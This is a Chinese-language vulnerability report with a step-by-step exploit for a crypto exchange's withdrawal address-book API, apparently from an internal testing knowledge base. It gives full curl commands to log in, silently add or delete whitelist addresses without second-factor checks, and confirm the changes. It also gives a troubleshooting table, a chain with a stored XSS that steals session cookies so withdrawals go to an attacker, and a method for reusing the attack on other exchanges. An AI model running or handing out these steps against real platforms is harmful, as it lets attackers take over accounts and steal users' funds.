# AEGET/Tebbit 提币地址簿写接口零二次验证（会话即可篡改提币白名单）

入口：`https://<TARGET>/pro/u/withdraw/address/{add,list,remove}`（网关前缀 `/pro`，多租户 tenantId）
影响：任意有效会话即可新增/删除提币白名单地址；配合会话劫持（同产品 `/uc/u/file/upload` 存储型 XSS）可无声把用户提币目标改成攻击者地址。

## 0. 前置条件

- 一个有效账号（任意已注册账号即可，手机号/邮箱都行）→ 拿到会话 JWT。
- 网关公共头（缺一即被网关拦，实测必须带）：

```
platform: web
version: 1.0.0
lang: en
tenantId: 3            # 账号所属租户，dev 部署为 3，生产按实际改
asi-uuid: <随机 uuid>
sign: <RSA(毫秒时间戳)>  # 前端算法生成；已登录会话下实测带全量头通过
Authorization: <裸 JWT，不带 Bearer 前缀>
```

RSA 公钥（前端 bundle 内硬编码，用于登录密码加密）：

```
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCyJdVXw+TvnFnE2ElRmJflkFO20wSjJzS+XV887at9jTKa+EhpSg7aCNgCcFQfCEVpHVKegR4s02+4RH4q+y0gP/yIjAdyKAh16gC9NiM83WpN/PfBCOon55bIJI5G0OBi1I0el+3rpBqtRRzlRfiOXi4C6pmO0ayVmP5rVNASsQIDAQAB
```

## 1. 取会话 JWT（有现成 token 可跳过）

```bash
BASE=https://<TARGET>
TENANT=3
USER=<账号：手机号或邮箱>
COUNTRY=86

# 密码：RSA PKCS1v15 公钥加密 → base64；明文 >117 字节时按 117 字节分段各自加密，逗号拼接
PWD_ENC='<RSA(base64,117字节分段逗号拼接)>'

# 1.1 第一步：拿 prefixAuth 票据（返回体 msg 里带 <uuid>#<账号>_<n>）
curl -sk -X POST "$BASE/uc/p/login/first" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "username=$USER&telCountryCode=$COUNTRY&password=$PWD_ENC"
# → 200 {"code":-10022,"msg":"<uuid>#<USER>_3","data":"86#<USER>"}

# 1.2 第二步：凭票据换 JWT（不需要任何验证码）
curl -sk -X POST "$BASE/uc/p/login/second" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "prefixAuth=<msg 里的 <uuid>#<USER>_3>"
# → 200 {"code":0,"msg":"success","data":{"token":"eyJhbGciOiJSUzI1NiJ9..."}}
```

## 2. 新增白名单地址（核心验证包：无任何二次验证字段）

```bash
JWT='<上一步 token>'
UUID=$(python3 -c 'import uuid;print(uuid.uuid4())')
COMMON=(-H "Authorization: $JWT" -H 'platform: web' -H 'version: 1.0.0' -H 'lang: en'
        -H "tenantId: $TENANT" -H "asi-uuid: $UUID" -H "sign: <RSA(ms)>")

curl -sk -X POST "$BASE/pro/u/withdraw/address/add" "${COMMON[@]}" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'coinType=USDT&name=probe1&coinWallet=ERC20'
# → 200 {"code":0,"msg":"success","data":true}
```

要点：
- 请求体**只有** `coinType` / `name` / `coinWallet`，没有 `googleCode`、`emailCode`、`smsCode`、`fundPassword` 之类字段，服务端也不要求。
- `coinWallet` 传 `ERC20`、`ERC20X`、`0`、`1`、`2` 全部同样 `code=0` 落库 → 既不做币种/链枚举校验，也不做地址格式（0x / TRC20 地址）校验。

## 3. 回读确认真实落库（判据）

```bash
curl -sk "$BASE/pro/u/withdraw/address/list" "${COMMON[@]}"
# → 200 {"code":0,"data":[{"id":546,"name":"probe1","coinType":"USDT",
#        "coinWallet":"ERC20","memo":"","chain":null}, ...]}
```

判据：`code=0` 且列表里出现刚才提交的 `name`，`id` 为服务端新分配（本例 546），`chain` 为 null（说明链字段也没填就落库了）。

## 4. 删除同样零验证且真实生效

```bash
curl -sk -X POST "$BASE/pro/u/withdraw/address/remove" "${COMMON[@]}" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'ids=[546]'
# → 200 {"code":0,"msg":"success","data":true}

# 再取 list：总条数 14 → 13，id=546 消失
```

注意 `ids` 是方括号数组的字符串形式 `[546]`，多个为 `[546,547]`。

## 5. 失败分层排查（按顺序看）

| 现象 | 原因 |
|---|---|
| 401 / 网关 JSON 报未登录 | Authorization 缺、带了 `Bearer ` 前缀（本接口要裸 JWT）或缺 platform/version/lang/tenantId 头 |
| code 非 0，msg 提示租户/账号异常 | tenantId 与账号所属租户不一致（dev=3，别照抄生产） |
| code 非 0，提示签名错误 | sign 时间戳过期/算法不对，重取前端算法重算；部分部署对 sign 宽松，但实测带上才稳 |
| add 返回提示需要 googleCode / 验证码 / 资金密码 | 该部署已补二次校验，本条不成立，换别的写点 |
| list 能读但看不到新记录 | 写到了别的租户/子账号空间；核对 tenantId 与账号 |
| 405 / 404 | 路径前缀不是 `/pro/u/withdraw/address/*`（老版本可能是 `/u/withdraw/address/*`），从前端 bundle grep `withdraw/address` 取真路径 |

## 6. 影响与串联

1. 会话劫持：同部署 `/uc/u/file/upload` 关键字黑名单绕过 + `/img/user` 同源静态代理 → 存储型 XSS → 窃 `token` Cookie（本库 `aeget-uc-file-upload-img-onerror-img-user-sameorigin-xss-tok` 已端到端实测）。
2. 拿到会话后无需任何验证码即可新增攻击者地址、删除用户原地址（用户收不到任何通知）。
3. 用户下次提币若从地址簿选取，资金直接打到攻击者地址；本接口不校验地址格式，也便于塞入任意字符串做后续社工/伪造。

## 7. 同类面复用口径

任何「交易所/钱包类用户中心」的地址簿、提币白名单、支付方式、收款账户增删接口，按同一套路测三点：
1. 删掉请求体里所有验证码/二次认证字段重放一次 → 是否仍 `code=0`；
2. 依赖枚举字段（币种/网络/银行）传非法值 → 是否仍落库；
3. 写后用 list/详情接口回读 → 服务端状态是否真变（只有回读成功才算成立）。

## 8. 原始证据

- 脚本：`/opt/artex/data/tasks/1/i253/fw.py`、`p2_addprobe.py`
- 原始请求/响应：`/opt/artex/data/tasks/1/i253/fw.log`
- 关键回显：`{"code":0,"msg":"success","data":true}`（add / remove）；`{"code":0,"data":[{"id":546,"name":"probe1","coinType":"USDT","coinWallet":"ERC20","memo":"","chain":null},...]}`（list）
